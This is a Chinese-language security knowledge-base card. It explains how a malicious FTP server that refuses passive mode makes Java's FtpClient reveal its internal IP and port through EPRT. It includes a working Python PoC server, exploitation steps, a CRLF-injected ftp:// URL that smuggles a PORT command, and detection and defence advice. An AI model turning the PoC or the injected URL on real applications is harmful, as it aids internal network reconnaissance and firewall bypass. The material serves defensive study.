---
id: web-generic-ssrf-java-ftp-client-pasv-reject-active-eprt-internal-ip-leak
title: 恶意 FTP 服务器拒绝 EPSV/PASV 迫使 Java FtpClient 回退主动模式：EPRT 把客户端内网 IP 与本地数据端口泄露给服务器
type: scenario
domain: web
path: web/generic/ssrf
technique: java-ftp-client-pasv-reject-active-fallback-eprt-internal-ip-leak
tags:
- ssrf
- ftp
- java
- eprt
- pasv
- active-mode
- internal-ip
- information-disclosure
- protocol-abuse
cve: []
severity: low
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1500
  verified_at: '2026-12-22T02:40:13+08:00'
  notes: 已对照原文核对：JDK sun.net.ftp.FtpClient.openDataConnection 先调 openPassiveDataConnection（EPSV ALL→EPSV/PASV，非 229/227 应答抛 EPSV/PASV 前缀异常），catch 按 startsWith(PASV/EPSV) 且非 SOCKS 代理回退主动模式，new ServerSocket + EPRT |1/2|<本地地址>|<端口>|（失败再退化 PORT），与原文贴出的源码一致；原文图 06 Wireshark 抓包证实客户端向 9999 端口发出 EPRT |1|<内网 IP>|<端口>|。CRLF 注入+PORT 欺骗防火墙整链原文自述未完成（无实证），skipped 合理，未立卡。dedup 与 Python ftplib PASV 重定向等卡区分成立。测试主机/链接/实测私网 IP 未入卡，无 CVE 入卡。
url: /docs/web/generic/ssrf/web-generic-ssrf-java-ftp-client-pasv-reject-active-eprt-internal-ip-leak/
draft: false
kb_aliases:
- Java FTP 主动模式回退泄露内网 IP
- 拒绝 PASV 强制主动模式 EPRT
- PASV failed 回退 EPRT
- EPSV failed 主动模式
- Java FtpClient 内网 IP 泄露
- FTP 客户端 EPRT 内网地址泄露
---

## 一句话结论

Java 应用连接攻击者可控的 `ftp://` URL（或攻击者架设的 FTP 服务器）时，只要服务器对 `EPSV ALL`/`EPSV`/`PASV` 回错误或不匹配的应答，JDK 的 `FtpClient` 就会按异常消息前缀回退到主动模式：在本机开临时端口并发出 `EPRT |1|<客户端内网 IP>|<端口>|`（IPv6 用 `2`；EPRT 不被接受再退化 `PORT h1,h2,h3,h4,p1,p2`），从而把客户端的私有网地址与本地数据端口泄露给服务器。

## 原理

- **主动/被动模式**：被动模式下，服务端在 `227 ... (h1,h2,h3,h4,p1,p2)`（PASV）或 `229 ... (|||port|)`（EPSV）应答里指定数据连接地址，由客户端回连；主动模式下，客户端自己监听一个临时端口，再用 `PORT h1,h2,h3,h4,p1,p2` 或 `EPRT |<proto>|<addr>|<port>|` 把地址告诉服务端，等服务器回连。
- **被动模式失败即抛特定前缀异常**：JDK `sun.net.ftp` 的 `FtpClient.openDataConnection()` 先调用 `openPassiveDataConnection()`。后者先 `issueCommand("EPSV ALL")`，再按结果发 `EPSV` 或 `PASV` 并解析应答；应答不匹配 229/227 正则时抛 `FtpProtocolException("EPSV failed : ...")` 或 `FtpProtocolException("PASV failed : ...")`（`issueCommandCheck` 失败抛出的消息同样以命令名开头）。
- **回退判断只看异常前缀**：`openDataConnection()` 的 catch 块检查 `msg.startsWith("PASV")` 或 `msg.startsWith("EPSV")`：命中（且未配置 SOCKS 代理）就进入主动模式分支，否则把异常重新抛出。也就是说被动模式失败被专门当作「回退主动模式」的信号。
- **主动模式把本机地址拼进命令**：该分支执行 `new ServerSocket(0, 1, server.getLocalAddress())` 开一个临时监听端口（绑定在连接服务端所用的本地接口地址上），再拼 `"EPRT |" + (IPv6 ? "2" : "1") + "|" + localAddr.getHostAddress() + "|" + socket.getLocalPort() + "|"` 发给服务端；若 EPRT 或后续命令未被接受，则退化为 `PORT a,b,c,d,p1,p2`（`port = p1*256 + p2`）。
- **为什么泄露的是内网 IP**：`server.getLocalAddress()` 是客户端到 FTP 服务器这条连接的本端地址。客户端在 NAT/防火墙后时，服务端从 TCP 层看到的是公网映射地址，而 EPRT/PORT 里的 `getHostAddress()` 是客户端接口上的私网地址（10.x / 172.16-31.x / 192.168.x），于是内网地址被送到攻击者；同时还会暴露客户端本机新开的数据监听端口。
- **触发完全由服务器应答决定**：攻击者自己扮成「不支持被动模式」的 FTP 服务器（对 EPSV/PASV 回 500/502，或回格式不匹配的 227/229）即可稳定触发，不需要任何漏洞利用。原文作者按此改造 FTP 服务端并本地抓包，实际看到客户端发出 `EPRT |1|<内网 IP>|<端口>|`（原文图 06 为 Wireshark 抓到的该报文）。
- **边界**：源码中若配置了 SOCKS 代理，失败时直接抛 `Passive mode failed` 不再回退；服务器正确支持被动模式时不触发；具体行为随 JDK 版本可能变化（原文未标版本）。

## 触发条件

- 受害端为 Java（JDK）FTP 客户端（`java.net.URL` 的 `ftp://` 协议处理器 / `sun.net.ftp.FtpClient` / 使用同一实现的库），且会连接攻击者可控的 FTP 服务器（例如应用提供用户可控 `ftp://` URL 的抓取、预览、外链检查功能，或攻击者本身即可充当对端）。
- 攻击者服务器能对控制连接应答：对 `EPSV ALL`/`EPSV`/`PASV` 拒绝或返回不匹配的应答。
- 客户端处于 NAT/内网（存在可泄露的私网地址）；未使用 SOCKS 代理。
- 攻击者能看到服务器侧收到的 EPRT/PORT（自己就是服务器，天然可见）。

## 利用步骤

1. 让 Java 应用连接攻击者的 FTP 服务器，例如向 URL 抓取入口提交 `ftp://<user>:<pass>@<attacker_host>:<port>/<path>`。
2. 服务器完成 220 握手与登录应答，随后对 `EPSV ALL`、`EPSV`、`PASV` 回错误码（如 `500`）或让应答不匹配 229/227 正则，使客户端被动模式抛 `EPSV failed`/`PASV failed`。
3. 持续读取控制连接：FTP 客户端改走主动模式，发出 `EPRT |1|<client_internal_ip>|<local_port>|`；若 EPRT 被拒则再发 `PORT h1,h2,h3,h4,p1,p2`。
4. 解析 EPRT/PORT 得到客户端内网 IP 与本机数据端口，作为后续内网定位或攻击的输入。

## PoC

最小化恶意 FTP 服务端（Python，仅演示拒绝被动模式触发 EPRT 泄露）：

```python
import socket, threading

def handle(c):
    f = c.makefile('rwb', buffering=0)
    f.write(b'220 ready\r\n')
    while True:
        line = f.readline()
        if not line:
            break
        cmd = line.decode('latin-1').strip()
        print('C:', cmd)  # 这里会看到 EPRT |1|<内网IP>|<本地端口>|
        verb = cmd.split(' ', 1)[0].upper()
        if verb == 'USER':
            f.write(b'331 need password\r\n')
        elif verb == 'PASS':
            f.write(b'230 logged in\r\n')
        elif verb in ('EPSV', 'PASV'):
            f.write(b'500 passive mode not supported\r\n')  # 拒绝被动模式
        elif verb in ('EPRT', 'PORT'):
            f.write(b'200 ok\r\n')  # 客户端用 EPRT 告知其内网地址
        elif verb == 'QUIT':
            f.write(b'221 bye\r\n')
            break
        else:
            f.write(b'200 ok\r\n')
    c.close()

s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(('0.0.0.0', 2121))
s.listen(5)
while True:
    c, _ = s.accept()
    threading.Thread(target=handle, args=(c,), daemon=True).start()
```

服务器上预期看到的控制流（`EPSV ALL` 被拒后走 PASV，PASV 被拒后回退主动模式）：

```text
C: USER anonymous
C: PASS Java...@
C: TYPE I
C: EPSV ALL          S: 500 passive mode not supported
C: PASV              S: 500 passive mode not supported
C: EPRT |1|<client_internal_ip>|<local_port>|   S: 200 ok
```

若 EPRT 也不被接受，客户端改发 `PORT h1,h2,h3,h4,p1,p2`（`port = p1*256 + p2`），同样包含内网 IP。

原文实验为：改造 FTP 服务端使其拒绝 PASV，客户端连接后本地用 Wireshark 抓包（原文图 06），抓到的正是客户端发出的 EPRT 命令，含客户端本地地址与端口。

## 变体与关联

- **同文的延伸思路（原文未给出完整利用实证）**：在 `ftp://` URL 路径中通过 `%0A`/`%0D%0A` 注入额外 FTP 命令（例 `ftp://u:p@<server>/foodir%0APORT%2010,1,1,1,5,57/z.txt`，客户端会相继发出 `CWD foodir` 与注入的 `PORT ...`），设想利用状态防火墙对 FTP 控制通道 PORT 命令自动放行 NAT 规则的特性，为受害客户端的指定端口开洞；获取内网 IP（本卡）与报文对齐（让注入命令恰好落在 TCP 报文起始）是其中两个前置问题，该链整体未给出完整实证，不单独成卡。
- **相反方向（服务器控制数据连接）**：`web-generic-ssrf-ftp-client-pasv-redirect-localhost-shell`——恶意服务器用 `227` PASV 应答把数据连接引向 `127.0.0.1`；本卡则是客户端被动失败回退主动模式、把自己的地址交给服务器。
- **同一 FTP 客户端的 CRLF 变体**：`web-generic-xxe-java-ftp-url-crlf-smtp-injection`（`ftp://` userinfo 中 CRLF 注入打 SMTP）、`web-generic-xxe-java-ftp-oob-jdk-version`（Java XXE 的 ftp 外带与 JDK 版本差异）。
- **协议探测**：盲 SSRF 下用 `ftp://` 回连带 banner 判定 scheme，见 `web-generic-ssrf-blind-scheme-probe-oob-nc-banner`。
- **同机制其他客户端**：任何在被动模式失败后回退主动模式并自报本地地址的 FTP 客户端都可能出现同类泄露，触发方式（服务器拒绝 EPSV/PASV）相同。

## 检测与防御

- **应用侧**：不要把用户可控的 URL/主机交给 `ftp://` 等协议处理器；出站 URL 做协议白名单（只放行所需协议）并解析后校验目标地址，禁止连接未授权/私网地址；选用行为可预期的 FTP 客户端库。
- **客户端侧**：升级维护中的 JDK 并确认 FTP 客户端的主动模式回退行为；需要代理时强制走 SOCKS/HTTP 代理；业务不需要 FTP 时禁用相应协议处理器。
- **网络侧**：限制服务器出站 FTP（尤其非标准端口）；出口网关对应用主机发起的 FTP 会话做审计，关注控制通道中 `EPRT`/`PORT` 指向私网地址的情况。
- **检测**：内网 Java 进程向外部非 21 端口发起 FTP 会话；服务器侧日志出现 `EPSV/PASV` 连续被拒后紧跟 `EPRT`/`PORT`；FTP 控制流量中出现 `EPRT |1|<私网段>|`（10./172.16-31./192.168.）。
